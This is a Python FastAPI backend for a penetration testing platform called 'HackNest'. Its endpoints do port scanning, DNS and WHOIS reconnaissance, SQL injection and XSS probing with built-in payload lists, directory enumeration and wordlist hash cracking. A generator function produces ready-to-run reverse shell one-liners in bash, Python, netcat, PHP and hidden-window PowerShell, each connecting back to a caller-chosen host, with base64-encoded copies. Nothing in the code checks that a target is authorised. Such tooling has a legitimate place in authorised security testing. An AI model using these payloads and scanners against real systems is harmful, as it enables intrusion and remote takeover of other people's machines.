from fastapi import FastAPI, APIRouter, HTTPException, WebSocket, WebSocketDisconnect
from fastapi.responses import FileResponse, StreamingResponse
from dotenv import load_dotenv
from starlette.middleware.cors import CORSMiddleware
from motor.motor_asyncio import AsyncIOMotorClient
import os
import logging
from pathlib import Path
from pydantic import BaseModel, Field
from typing import List, Optional, Dict, Any
import uuid
from datetime import datetime
import asyncio
import subprocess
import json
import socket
import hashlib
import requests
import dns.resolver
import whois as python_whois
import re
import base64
import threading
import time
from urllib.parse import urljoin, urlparse
import ssl
import concurrent.futures
from io import BytesIO
import zipfile

ROOT_DIR = Path(__file__).parent
load_dotenv(ROOT_DIR / '.env')

# MongoDB connection
mongo_url = os.environ['MONGO_URL']
client = AsyncIOMotorClient(mongo_url)
db = client[os.environ.get('DB_NAME', 'hacknest_db')]

# Create the main app without a prefix
app = FastAPI(title="HackNest - Comprehensive Penetration Testing Platform", version="1.0.0")

# Create a router with the /api prefix
api_router = APIRouter(prefix="/api")

# WebSocket manager for real-time updates
class ConnectionManager:
    def __init__(self):
        self.active_connections: List[WebSocket] = []

    async def connect(self, websocket: WebSocket):
        await websocket.accept()
        self.active_connections.append(websocket)

    def disconnect(self, websocket: WebSocket):
        self.active_connections.remove(websocket)

    async def send_personal_message(self, message: str, websocket: WebSocket):
        await websocket.send_text(message)

    async def broadcast(self, message: str):
        for connection in self.active_connections:
            try:
                await connection.send_text(message)
            except:
                pass

manager = ConnectionManager()

# Pydantic Models
class Target(BaseModel):
    id: str = Field(default_factory=lambda: str(uuid.uuid4()))
    name: str
    url: str
    ip: Optional[str] = None
    description: Optional[str] = None
    created_at: datetime = Field(default_factory=datetime.utcnow)
    status: str = "active"

class ScanResult(BaseModel):
    id: str = Field(default_factory=lambda: str(uuid.uuid4()))
    target_id: str
    scan_type: str
    result: Dict[str, Any]
    timestamp: datetime = Field(default_factory=datetime.utcnow)
    status: str = "completed"

class PortScanRequest(BaseModel):
    target: str
    ports: Optional[str] = "1-1000"
    scan_type: Optional[str] = "tcp"

class WebTestRequest(BaseModel):
    url: str
    test_type: str  # sql_injection, xss, directory_enum, etc.
    parameters: Optional[Dict[str, Any]] = {}

class HashCrackRequest(BaseModel):
    hash_value: str
    hash_type: Optional[str] = "auto"
    wordlist: Optional[str] = "common"

class ReportRequest(BaseModel):
    target_id: str
    include_sections: List[str] = ["all"]
    format: str = "html"

# Core Penetration Testing Functions

# Network Reconnaissance
async def port_scan_tcp(target: str, ports: str):
    """Async TCP port scanning"""
    results = []
    try:
        # Parse port range
        if '-' in ports:
            start, end = map(int, ports.split('-'))
            port_range = range(start, end + 1)
        else:
            port_range = [int(ports)]
        
        async def scan_port(port):
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(target, port),
                    timeout=1.0
                )
                writer.close()
                await writer.wait_closed()
                return {"port": port, "status": "open", "service": await get_service_name(port)}
            except:
                return {"port": port, "status": "closed", "service": ""}
        
        # Concurrent scanning
        tasks = [scan_port(port) for port in list(port_range)[:100]]  # Limit to 100 ports
        results = await asyncio.gather(*tasks)
        
        return [r for r in results if r["status"] == "open"]
        
    except Exception as e:
        return {"error": str(e)}

async def get_service_name(port):
    """Get service name for port"""
    common_ports = {
        21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
        80: "HTTP", 110: "POP3", 143: "IMAP", 443: "HTTPS", 993: "IMAPS",
        995: "POP3S", 3306: "MySQL", 5432: "PostgreSQL", 6379: "Redis",
        27017: "MongoDB", 3389: "RDP", 5900: "VNC"
    }
    return common_ports.get(port, "Unknown")

async def dns_enumeration(domain: str):
    """DNS reconnaissance and subdomain enumeration"""
    results = {"domain": domain, "records": {}, "subdomains": []}
    
    try:
        # DNS record types
        record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME']
        
        for record_type in record_types:
            try:
                answers = dns.resolver.resolve(domain, record_type)
                results["records"][record_type] = [str(rdata) for rdata in answers]
            except:
                results["records"][record_type] = []
        
        # Common subdomain enumeration
        common_subs = ['www', 'mail', 'ftp', 'admin', 'api', 'dev', 'test', 'staging', 'blog']
        for sub in common_subs:
            try:
                full_domain = f"{sub}.{domain}"
                dns.resolver.resolve(full_domain, 'A')
                results["subdomains"].append(full_domain)
            except:
                pass
                
        return results
        
    except Exception as e:
        return {"error": str(e)}

async def whois_lookup(domain: str):
    """WHOIS information gathering"""
    try:
        w = python_whois.whois(domain)
        return {
            "domain": domain,
            "registrar": w.registrar,
            "creation_date": str(w.creation_date) if w.creation_date else None,
            "expiration_date": str(w.expiration_date) if w.expiration_date else None,
            "name_servers": w.name_servers,
            "emails": w.emails
        }
    except Exception as e:
        return {"error": str(e)}

# Web Application Testing
async def sql_injection_test(url: str, parameters: Dict[str, str]):
    """Basic SQL injection testing"""
    results = {"url": url, "vulnerable": False, "findings": []}
    
    sql_payloads = [
        "' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' /*",
        "admin'--", "admin'/*", "' OR 1=1--", "' UNION SELECT NULL--"
    ]
    
    try:
        for param_name, param_value in parameters.items():
            for payload in sql_payloads:
                test_params = parameters.copy()
                test_params[param_name] = payload
                
                response = requests.get(url, params=test_params, timeout=5)
                
                # Check for SQL error messages
                error_patterns = [
                    r"SQL syntax.*MySQL", r"Warning.*mysql_.*", r"valid MySQL result",
                    r"PostgreSQL.*ERROR", r"Warning.*pg_.*", r"valid PostgreSQL result",
                    r"SQLite.*error", r"sqlite3.OperationalError"
                ]
                
                for pattern in error_patterns:
                    if re.search(pattern, response.text, re.IGNORECASE):
                        results["vulnerable"] = True
                        results["findings"].append({
                            "parameter": param_name,
                            "payload": payload,
                            "evidence": "SQL error detected"
                        })
                        break
                        
    except Exception as e:
        results["error"] = str(e)
    
    return results

async def xss_test(url: str, parameters: Dict[str, str]):
    """Basic XSS testing"""
    results = {"url": url, "vulnerable": False, "findings": []}
    
    xss_payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')",
        "<svg onload=alert('XSS')>",
        "';alert('XSS');//"
    ]
    
    try:
        for param_name, param_value in parameters.items():
            for payload in xss_payloads:
                test_params = parameters.copy()
                test_params[param_name] = payload
                
                response = requests.get(url, params=test_params, timeout=5)
                
                if payload in response.text:
                    results["vulnerable"] = True
                    results["findings"].append({
                        "parameter": param_name,
                        "payload": payload,
                        "evidence": "Payload reflected in response"
                    })
                    
    except Exception as e:
        results["error"] = str(e)
    
    return results

async def directory_enumeration(url: str):
    """Directory and file enumeration"""
    results = {"url": url, "found": []}
    
    common_dirs = [
        "admin", "administrator", "api", "backup", "config", "css", "dev",
        "images", "js", "login", "panel", "private", "test", "uploads", "wp-admin"
    ]
    
    common_files = [
        "robots.txt", "sitemap.xml", ".htaccess", "web.config", "crossdomain.xml",
        "phpinfo.php", "config.php", "backup.sql", "database.sql"
    ]
    
    try:
        # Check directories
        for directory in common_dirs:
            test_url = urljoin(url, directory + "/")
            response = requests.get(test_url, timeout=3)
            if response.status_code == 200:
                results["found"].append({
                    "type": "directory",
                    "path": directory + "/",
                    "status_code": response.status_code,
                    "size": len(response.content)
                })
        
        # Check files
        for file in common_files:
            test_url = urljoin(url, file)
            response = requests.get(test_url, timeout=3)
            if response.status_code == 200:
                results["found"].append({
                    "type": "file",
                    "path": file,
                    "status_code": response.status_code,
                    "size": len(response.content)
                })
                
    except Exception as e:
        results["error"] = str(e)
    
    return results

# Hash and Password Tools
def identify_hash_type(hash_value: str):
    """Identify hash type based on length and pattern"""
    hash_length = len(hash_value)
    
    if hash_length == 32 and re.match(r'^[a-fA-F0-9]{32}$', hash_value):
        return "MD5"
    elif hash_length == 40 and re.match(r'^[a-fA-F0-9]{40}$', hash_value):
        return "SHA1"
    elif hash_length == 64 and re.match(r'^[a-fA-F0-9]{64}$', hash_value):
        return "SHA256"
    elif hash_length == 128 and re.match(r'^[a-fA-F0-9]{128}$', hash_value):
        return "SHA512"
    elif hash_value.startswith('$2a$') or hash_value.startswith('$2b$'):
        return "bcrypt"
    elif hash_value.startswith('$1$'):
        return "MD5crypt"
    else:
        return "Unknown"

async def crack_hash(hash_value: str, hash_type: str = "auto", wordlist: str = "common"):
    """Basic hash cracking"""
    if hash_type == "auto":
        hash_type = identify_hash_type(hash_value)
    
    # Common passwords for demo
    common_passwords = [
        "password", "123456", "admin", "root", "test", "guest", "user",
        "password123", "admin123", "qwerty", "letmein", "welcome"
    ]
    
    results = {
        "hash": hash_value,
        "hash_type": hash_type,
        "cracked": False,
        "password": None,
        "attempts": 0
    }
    
    try:
        for password in common_passwords:
            results["attempts"] += 1
            
            if hash_type == "MD5":
                test_hash = hashlib.md5(password.encode()).hexdigest()
            elif hash_type == "SHA1":
                test_hash = hashlib.sha1(password.encode()).hexdigest()
            elif hash_type == "SHA256":
                test_hash = hashlib.sha256(password.encode()).hexdigest()
            elif hash_type == "SHA512":
                test_hash = hashlib.sha512(password.encode()).hexdigest()
            else:
                continue
                
            if test_hash.lower() == hash_value.lower():
                results["cracked"] = True
                results["password"] = password
                break
                
    except Exception as e:
        results["error"] = str(e)
    
    return results

# Payload Generation
def generate_reverse_shell(shell_type: str, lhost: str, lport: int):
    """Generate reverse shell payloads"""
    payloads = {
        "bash": f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
        "python": f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
        "nc": f"nc -e /bin/sh {lhost} {lport}",
        "php": f"<?php $sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");?>",
        "powershell": f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"{lhost}\",{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..255|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"
    }
    
    return {
        "shell_type": shell_type,
        "lhost": lhost,
        "lport": lport,
        "payload": payloads.get(shell_type, "Unsupported shell type"),
        "base64": base64.b64encode(payloads.get(shell_type, "").encode()).decode()
    }

# API Routes

# WebSocket endpoint for real-time updates
@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    await manager.connect(websocket)
    try:
        while True:
            data = await websocket.receive_text()
            await manager.send_personal_message(f"Message received: {data}", websocket)
    except WebSocketDisconnect:
        manager.disconnect(websocket)

# Basic Routes
@api_router.get("/")
async def root():
    return {"message": "HackNest API - Comprehensive Penetration Testing Platform", "version": "1.0.0"}

@api_router.get("/health")
async def health_check():
    return {"status": "healthy", "timestamp": datetime.utcnow()}

# Target Management
@api_router.post("/targets", response_model=Target)
async def create_target(target: Target):
    target_dict = target.dict()
    await db.targets.insert_one(target_dict)
    return target

@api_router.get("/targets", response_model=List[Target])
async def get_targets():
    targets = await db.targets.find().to_list(1000)
    return [Target(**target) for target in targets]

@api_router.get("/targets/{target_id}", response_model=Target)
async def get_target(target_id: str):
    target = await db.targets.find_one({"id": target_id})
    if not target:
        raise HTTPException(status_code=404, detail="Target not found")
    return Target(**target)

@api_router.delete("/targets/{target_id}")
async def delete_target(target_id: str):
    result = await db.targets.delete_one({"id": target_id})
    if result.deleted_count == 0:
        raise HTTPException(status_code=404, detail="Target not found")
    return {"message": "Target deleted successfully"}

# Network Reconnaissance
@api_router.post("/scan/port")
async def port_scan(request: PortScanRequest):
    await manager.broadcast(f"Starting port scan on {request.target}")
    
    if request.scan_type == "tcp":
        result = await port_scan_tcp(request.target, request.ports)
    else:
        result = {"error": "UDP scanning not implemented yet"}
    
    scan_result = ScanResult(
        target_id=request.target,
        scan_type="port_scan",
        result=result
    )
    
    await db.scan_results.insert_one(scan_result.dict())
    await manager.broadcast(f"Port scan completed on {request.target}")
    
    return result

@api_router.get("/recon/dns/{domain}")
async def dns_recon(domain: str):
    await manager.broadcast(f"Starting DNS reconnaissance on {domain}")
    result = await dns_enumeration(domain)
    await manager.broadcast(f"DNS reconnaissance completed on {domain}")
    return result

@api_router.get("/recon/whois/{domain}")
async def whois_recon(domain: str):
    result = await whois_lookup(domain)
    return result

# Web Application Testing
@api_router.post("/webtest/sql")
async def sql_injection_testing(request: WebTestRequest):
    await manager.broadcast(f"Starting SQL injection test on {request.url}")
    result = await sql_injection_test(request.url, request.parameters)
    await manager.broadcast(f"SQL injection test completed on {request.url}")
    return result

@api_router.post("/webtest/xss")
async def xss_testing(request: WebTestRequest):
    await manager.broadcast(f"Starting XSS test on {request.url}")
    result = await xss_test(request.url, request.parameters)
    await manager.broadcast(f"XSS test completed on {request.url}")
    return result

@api_router.get("/webtest/directory/{url:path}")
async def directory_enum(url: str):
    await manager.broadcast(f"Starting directory enumeration on {url}")
    result = await directory_enumeration(url)
    await manager.broadcast(f"Directory enumeration completed on {url}")
    return result

# Hash and Password Tools
@api_router.post("/hash/identify")
async def hash_identification(hash_request: Dict[str, str]):
    hash_value = hash_request.get("hash", "")
    hash_type = identify_hash_type(hash_value)
    return {"hash": hash_value, "type": hash_type}

@api_router.post("/hash/crack")
async def hash_cracking(request: HashCrackRequest):
    await manager.broadcast(f"Starting hash cracking for {request.hash_type} hash")
    result = await crack_hash(request.hash_value, request.hash_type, request.wordlist)
    await manager.broadcast(f"Hash cracking completed")
    return result

# Payload Generation
@api_router.post("/payload/reverse-shell")
async def reverse_shell_generator(payload_request: Dict[str, Any]):
    shell_type = payload_request.get("shell_type", "bash")
    lhost = payload_request.get("lhost", "127.0.0.1")
    lport = payload_request.get("lport", 4444)
    
    result = generate_reverse_shell(shell_type, lhost, lport)
    return result

# Scan Results
@api_router.get("/results", response_model=List[ScanResult])
async def get_scan_results():
    results = await db.scan_results.find().sort("timestamp", -1).to_list(100)
    return [ScanResult(**result) for result in results]

@api_router.get("/results/{target_id}")
async def get_target_results(target_id: str):
    results = await db.scan_results.find({"target_id": target_id}).sort("timestamp", -1).to_list(100)
    return [ScanResult(**result) for result in results]

# Include the router in the main app
app.include_router(api_router)

app.add_middleware(
    CORSMiddleware,
    allow_credentials=True,
    allow_origins=os.environ.get('CORS_ORIGINS', '*').split(','),
    allow_methods=["*"],
    allow_headers=["*"],
)

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

@app.on_event("shutdown")
async def shutdown_db_client():
    client.close()